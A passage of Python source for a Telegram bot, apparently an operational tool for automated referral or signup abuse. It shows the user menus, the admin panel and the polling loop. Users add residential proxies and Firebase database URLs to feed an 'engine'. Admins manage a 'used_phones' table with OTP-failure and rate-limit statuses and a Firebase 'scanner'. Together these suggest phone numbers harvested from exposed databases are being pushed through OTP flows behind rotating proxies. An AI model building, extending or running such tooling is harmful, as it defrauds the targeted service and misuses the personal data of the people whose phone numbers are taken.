            f"🔐 Access: {access_status_text(u)}\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"<i>Each bot referral is counted once, after your friend joins the channels.</i>"
        )
        kb = K([[U("🟩 📤 Share Link", share)],
                [B("🟨 🔄 Refresh", "m:refer"), B("🟦 🏠 Main Menu", "m:menu")]])
        if mid:
            edit_message(chat_id, mid, text, kb=kb)
        else:
            send_message(chat_id, text, kb=kb)
        return
    if data == "m:prox":
        own = PM.alive_count(uid)
        total = one("SELECT COUNT(*) c FROM proxies")["c"]
        min_prox = get_int("min_proxies_user", 10)
        text = (
            f"⚙️ <b>PROXIES</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"🌐 Global alive: <b>{PM.alive_count()}</b> / {total}\n"
            f"👤 Your alive: <b>{own}</b> / min <b>{min_prox}</b>\n"
            f"🔌 Require proxy: {'🟩 ON' if get_int('require_proxy', 1) == 1 else '🟥 OFF'}\n\n"
            f"⚠️ You need at least <b>{min_prox}</b> alive proxies to start the engine.\n\n"
            f"Add residential proxies (http/https).\n"
            f"Format: <code>http://user:pass@ip:port</code>"
        )
        kb = K([
            [B("🟩 ➕ Add Proxies", "prx:add"), B("🟨 🧪 Test Mine", "prx:test")],
            [B("🟥 🗑 Clear Mine", "prx:clear"), B("🟦 🏠 Main Menu", "m:menu")],
        ])
        if mid:
            edit_message(chat_id, mid, text, kb=kb)
        else:
            send_message(chat_id, text, kb=kb)
        return
    if data == "prx:add":
        ask(chat_id, uid, "add_proxy",
            "🌐 <b>Send proxies</b> — one per line.\n"
            "Example:\n<code>http://user:pass@45.38.107.97:6014</code>")
        return
    if data == "prx:test":
        rows = q("SELECT url FROM proxies WHERE owner_id=?", (uid,))
        if not rows:
            send_message(chat_id, "📭 You have no proxies.",
                         kb=K([[B("🟦 🏠 Main Menu", "m:menu")]]))
            return
        urls = [r["url"] for r in rows]
        def run():
            with ThreadPoolExecutor(max_workers=10) as ex:
                res = list(ex.map(lambda u: (u, probe_proxy(u)), urls))
            alive, dead = 0, []
            for u, a in res:
                x("UPDATE proxies SET alive=? WHERE url=?", (1 if a else 0, u))
                if a:
                    alive += 1
                else:
                    dead.append(u)
            PM.reload()
            min_prox = get_int("min_proxies_user", 10)
            msg = (f"🧪 <b>Proxy test done</b>\n"
                   f"✅ Alive: {alive}/{len(urls)}\n"
                   f"🎯 Min required: {min_prox}")
            if dead:
                msg += "\n\n🔴 <b>Dead:</b>\n" + "\n".join(
                    f"• <code>{E(mask_proxy(short(d, 55)))}</code>" for d in dead[:10])
            if alive < min_prox:
                msg += f"\n\n⚠️ Need {min_prox - alive} more alive proxies."
            send_message(chat_id, msg,
                         kb=K([[B("🟦 ⚙️ Proxies", "m:prox")],
                               [B("🟩 🏠 Main Menu", "m:menu")]]))
        threading.Thread(target=run, daemon=True).start()
        send_message(chat_id, "⏳ Testing your proxies…")
        return
    if data == "prx:clear":
        x("DELETE FROM proxies WHERE owner_id=?", (uid,))
        PM.reload()
        send_message(chat_id, "✅ Your proxies removed.", kb=user_menu_kb(uid))
        return
    if data.startswith("fb:del:"):
        try:
            fid = int(data.split(":")[2])
        except Exception:
            return
        row = one("SELECT * FROM firebases WHERE id=?", (fid,))
        if row and row["submitted_by"] == uid:
            x("DELETE FROM firebases WHERE id=?", (fid,))
        show_fb_list(chat_id, uid, mid=mid)
        return
    if data == "m:help":
        text = (
            f"🛟 <b>HELP</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"1. Join required channels, press ✅ I've Verified.\n"
            f"2. Set your <b>💎 My Referral Code</b> (your TRBZ code).\n"
            f"3. Refer <b>{get_int('req_refs', 3)}</b> friends → "
            f"<b>{get_float('access_hours', 1.0)}h</b> unlimited access.\n"
            f"4. Add at least <b>{get_int('min_proxies_user', 10)}</b> alive proxies.\n"
            f"5. Add Firebase URLs (one per line).\n"
            f"6. Press 🚀 Start Engine — live progress every 4s.\n"
            f"7. Stop anytime with 🛑.\n\n"
            f"⚠️ A Firebase URL can only belong to one user.\n"
            f"📞 Support: {E(get_setting('owner_contact', '@brutaldeu'))}"
        )
        send_message(chat_id, text, kb=user_menu_kb(uid))
        return
    if data == "m:admin":
        if is_admin(uid):
            admin_home_view(chat_id, uid, mid=mid)
        else:
            send_message(chat_id, "❌ Admin only.")
        return

def admin_route(uid, chat_id, mid, data):
    parts = data.split(":")
    cmd = parts[1] if len(parts) > 1 else ""
    arg = parts[2] if len(parts) > 2 else ""

    if cmd == "home":
        admin_home_view(chat_id, uid, mid=mid)
    elif cmd == "stats":
        admin_stats_view(chat_id, uid, mid=mid)
    elif cmd == "users":
        admin_users_view(chat_id, uid, int(arg or 0), mid=mid)
    elif cmd == "u":
        admin_user_detail(chat_id, uid, int(arg), mid=mid)
    elif cmd == "ban":
        x("UPDATE users SET banned=1 WHERE id=?", (int(arg),))
        admin_user_detail(chat_id, uid, int(arg), mid=mid)
    elif cmd == "unban":
        x("UPDATE users SET banned=0 WHERE id=?", (int(arg),))
        admin_user_detail(chat_id, uid, int(arg), mid=mid)
    elif cmd == "credit":
        ask(chat_id, uid, f"credit:{arg}",
            f"💰 Send hours to add for user <code>{arg}</code> (e.g., 1 or 2.5)")
    elif cmd == "reset":
        tid = int(arg)
        x("UPDATE users SET access_until=0, referrals=0, lifetime_referrals=0, own_ref_success=0, own_ref_fail=0 WHERE id=?", (tid,))
        admin_user_detail(chat_id, uid, tid, mid=mid)
    elif cmd == "delfb":
        tid = int(arg)
        x("DELETE FROM firebases WHERE submitted_by=?", (tid,))
        admin_user_detail(chat_id, uid, tid, mid=mid)
    elif cmd == "admins":
        admin_admins_view(chat_id, uid, mid=mid)
    elif cmd == "addadmin":
        ask(chat_id, uid, "addadmin", "🛡 Send the Telegram user ID to add as admin.")
    elif cmd == "deladmin":
        x("DELETE FROM admins WHERE id=?", (int(arg),))
        admin_admins_view(chat_id, uid, mid=mid)
    elif cmd == "channels":
        admin_channels_view(chat_id, uid, mid=mid)
    elif cmd == "chadd":
        ask(chat_id, uid, "chadd",
            "📢 Send channel in format:\n"
            "<code>chat_id | title | link</code>\n"
            "Example:\n<code>@mychannel | My Channel | https://t.me/mychannel</code>\n"
            "Bot must be admin in the channel.")
    elif cmd == "delch":
        x("DELETE FROM channels WHERE id=?", (int(arg),))
        with CH_CHECK_LOCK:
            CH_CHECK_CACHE.clear()
        admin_channels_view(chat_id, uid, mid=mid)
    elif cmd == "pause":
        x("UPDATE channels SET paused=1 WHERE id=?", (int(arg),))
        with CH_CHECK_LOCK:
            CH_CHECK_CACHE.clear()
        admin_channels_view(chat_id, uid, mid=mid)
    elif cmd == "resume":
        x("UPDATE channels SET paused=0 WHERE id=?", (int(arg),))
        with CH_CHECK_LOCK:
            CH_CHECK_CACHE.clear()
        admin_channels_view(chat_id, uid, mid=mid)
    elif cmd == "settings":
        admin_settings_view(chat_id, uid, mid=mid)
    elif cmd == "set":
        ask(chat_id, uid, f"set:{arg}",
            f"✏️ Send new value for <b>{E(arg)}</b>:")
    elif cmd == "tgl":
        if arg == "require_proxy":
            set_setting("require_proxy", "0" if get_int("require_proxy", 1) == 1 else "1")
        elif arg == "maintenance":
            set_setting("maintenance", "0" if get_setting("maintenance", "0") == "1" else "1")
        elif arg == "otp_debug":
            set_setting("otp_debug", "0" if get_setting("otp_debug", "0") == "1" else "1")
        admin_settings_view(chat_id, uid, mid=mid)
    elif cmd == "fbs":
        admin_fbs_view(chat_id, uid, int(arg or 0), mid=mid)
    elif cmd == "fbdel":
        x("DELETE FROM firebases WHERE id=?", (int(arg),))
        admin_fbs_view(chat_id, uid, 0, mid=mid)
    elif cmd == "proxies":
        admin_proxies_view(chat_id, uid, int(arg or 0), mid=mid)
    elif cmd == "padd":
        ask(chat_id, uid, "addproxy_admin",
            "🌐 Send proxy lines (one per line). Format:\n"
            "<code>http://user:pass@ip:port</code>")
    elif cmd == "ptest":
        send_message(chat_id, "⏳ Testing all proxies…")
        def run():
            urls = [r["url"] for r in q("SELECT url FROM proxies")]
            if not urls:
                send_message(chat_id, "📭 No proxies.", kb=K([[B("🟦 🏠 Admin", "ad:home")]]))
                return
            with ThreadPoolExecutor(max_workers=10) as ex:
                res = list(ex.map(lambda u: (u, probe_proxy(u)), urls))
            alive = 0
            for u, a in res:
                x("UPDATE proxies SET alive=? WHERE url=?", (1 if a else 0, u))
                if a:
                    alive += 1
            PM.reload()
            send_message(chat_id, f"🧪 Proxy test: ✅ {alive}/{len(urls)} alive",
                         kb=K([[B("🟦 🌐 Proxies", "ad:proxies:0")],
                               [B("🟦 🏠 Admin", "ad:home")]]))
        threading.Thread(target=run, daemon=True).start()
    elif cmd == "pclear":
        x("DELETE FROM proxies WHERE fails>=10")
        PM.reload()
        admin_proxies_view(chat_id, uid, 0, mid=mid)
    elif cmd == "pdel":
        x("DELETE FROM proxies WHERE id=?", (int(arg),))
        PM.reload()
        admin_proxies_view(chat_id, uid, 0, mid=mid)
    elif cmd == "logs":
        admin_logs_view(chat_id, uid, mid=mid)
    elif cmd == "diag":
        send_message(chat_id, build_diag(), kb=K([[B("🟨 🔄 Refresh", "ad:diag")],
                                                  [B("🟦 🏠 Admin", "ad:home")]]))
    elif cmd == "export":
        do_export(chat_id)
    elif cmd == "bcast":
        ask(chat_id, uid, "bcast", "📣 Send broadcast message (HTML allowed, plain text ok).")
    elif cmd == "find":
        ask(chat_id, uid, "find", "🔎 Send user ID or @username.")
    elif cmd == "testfb":
        ask(chat_id, uid, "testfb", "🧪 Send Firebase URL to test scanner.")
    elif cmd == "phones":
        admin_phones_view(chat_id, uid, int(arg or 0), mid=mid)
    elif cmd == "phones_clear_all":
        x("DELETE FROM used_phones")
        send_message(chat_id, "🧹 All used phones cleared.", kb=K([[B("🟦 🏠 Admin", "ad:home")]]))
    elif cmd == "phones_clear_fail":
        x("DELETE FROM used_phones WHERE status NOT IN ('success')")
        send_message(chat_id, "🧹 Non-success phones cleared.", kb=K([[B("🟦 🏠 Admin", "ad:home")]]))
    elif cmd == "phones_revive":
        x("UPDATE used_phones SET attempts=1, status='retry' WHERE status NOT IN ('success')")
        send_message(chat_id, "♻️ Non-success phones revived (attempts=1).",
                     kb=K([[B("🟦 📱 Used Phones", "ad:phones:0")],
                           [B("🟦 🏠 Admin", "ad:home")]]))
    elif cmd == "refs":
        admin_refs_view(chat_id, uid, int(arg or 0), mid=mid)
    elif cmd == "jobs":
        admin_jobs_view(chat_id, uid, mid=mid)
    elif cmd == "jobstop":
        try:
            target = int(arg)
        except Exception:
            target = 0
        with JOBS_LOCK:
            j = JOBS.get(target)
        if j:
            j["event"].set()
            send_message(chat_id, f"🛑 Stopped job for user {target}.",
                         kb=K([[B("🟦 ⚡ Live Jobs", "ad:jobs")], [B("🟦 🏠 Admin", "ad:home")]]))
        else:
            send_message(chat_id, "❌ No such job.", kb=K([[B("🟦 🏠 Admin", "ad:home")]]))
    else:
        admin_home_view(chat_id, uid, mid=mid)

# ───────────────────────────── MESSAGE HANDLING ─────────────────────────────
def on_start(uid, tu, chat_id, payload):
    before = user(uid)
    u = ensure_user(tu)

    rid = 0
    if payload.startswith("ref_"):
        try:
            rid = int(payload[4:])
        except Exception:
            rid = 0
    if rid and rid != uid and user(rid):
        b = before or u
        if not b["referrer_id"] and not b["ref_credited"]:
            x("UPDATE users SET referrer_id=? WHERE id=?", (rid, uid))
            log("info", f"user {uid} attributed to {rid}", uid)

    missing = missing_channels(uid)
    if missing:
        send_join_ui(chat_id, uid, missing)
        return

    u = user(uid)
    if u and not u["verified_join"]:
        x("UPDATE users SET verified_join=1 WHERE id=?", (uid,))
    maybe_credit(uid)
    send_main(chat_id, uid)

def on_message(msg):
    if "from" not in msg or msg["from"].get("is_bot"):
        return
    tu = msg["from"]
    uid = tu["id"]
    chat_id = msg["chat"]["id"]
    text = msg.get("text") or ""
    u = ensure_user(tu)

    if u["banned"]:
        send_message(chat_id, f"🚫 You are banned. Contact "
                              f"{E(get_setting('owner_contact', '@brutaldeu'))}.")
        return
    if get_setting("maintenance", "0") == "1" and not is_admin(uid):
        send_message(chat_id, "🛠 Maintenance mode. Try again later.")
        return

    if text.startswith("/start"):
        payload = text.split(maxsplit=1)[1].strip() if len(text.split()) > 1 else ""
        on_start(uid, tu, chat_id, payload)
        return
    if text.startswith("/help"):
        send_message(chat_id,
                     f"🛟 Use the menu buttons. Support: "
                     f"{E(get_setting('owner_contact', '@brutaldeu'))}",
                     kb=user_menu_kb(uid))
        return
    if text.startswith("/admin"):
        if is_admin(uid):
            admin_home_view(chat_id, uid)
        else:
            send_message(chat_id, "❌ Admin only.")
        return
    if text.startswith("/id"):
        send_message(chat_id, f"🆔 Your ID: <code>{uid}</code>")
        return
    if text.startswith("/cancel"):
        with STATE_LOCK:
            STATE.pop(uid, None)
        send_main(chat_id, uid)
        return

    with STATE_LOCK:
        pending = STATE.get(uid)
    if pending and pending.get("type") == "prompt":
        handle_prompt(uid, chat_id, text)
        return

    if re.search(r"(firebaseio\.com|firebasedatabase\.app)", text, re.I):
        handle_add_fb(uid, chat_id, text)
        return

    send_message(chat_id, "👇 Use the menu buttons.", kb=user_menu_kb(uid))

# ───────────────────────────── POLLING / MAIN ─────────────────────────────
def poll_loop():
    offset = 0
    while True:
        try:
            r = requests.get(
                f"{TG_API}/getUpdates",
                params={"offset": offset, "timeout": 25,
                        "allowed_updates": json.dumps(["message", "callback_query"])},
                timeout=40,
            )
            js = r.json()
            if not js.get("ok"):
                time.sleep(2)
                continue
            for upd in js.get("result", []):
                offset = upd["update_id"] + 1
                try:
                    if "message" in upd:
                        on_message(upd["message"])
                    elif "callback_query" in upd:
                        on_cb(upd["callback_query"])
                except Exception as e:
                    log("err", f"update: {e}\n{traceback.format_exc()[:350]}")
        except Exception as e:
            log("err", f"poll: {e}")
            time.sleep(2)

def main():
    global BOT_USERNAME, PM
    if not BOT_TOKEN or "PUT_YOUR" in BOT_TOKEN:
        print("❌ Set BOT_TOKEN (env or top of file).")
        raise SystemExit(1)
    if not ADMIN_ID:
        print("❌ Set ADMIN_ID (env or top of file).")
        raise SystemExit(1)

    init_db()
    init_settings()

    # One-time migration from broken v3/v4 builds
    if get_setting("migrated_v5", "0") != "1":
        try:
            with DB_LOCK:
                CONN.execute(
                    "UPDATE used_phones SET attempts=1, status='retry' "
                    "WHERE status IN ('otp_invalid','otp_invalid_retry','not_eligible','apply_fail','req_429')"
                )
                CONN.commit()
        except Exception:
            pass
        set_setting("migrated_v5", "1")
        log("info", "v5 migration applied (revived retryable phones)")

    PM = ProxyManager()
    me = tg("getMe")
    if me:
        BOT_USERNAME = me.get("username", "trbzrefer_bot")
    # Polling is silent while a webhook is set; clear any stale one.
    tg("deleteWebhook", {"drop_pending_updates": False})
    log("info", f"bot started @{BOT_USERNAME} · admin {ADMIN_ID}")

    threading.Thread(target=refresh_proxies_startup, daemon=True).start()
    threading.Thread(target=ticker, daemon=True).start()

    print(f"{GRN}{B1}TRBZ Bot online{R} — press Ctrl+C to stop", flush=True)
    poll_loop()

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\nStopped.")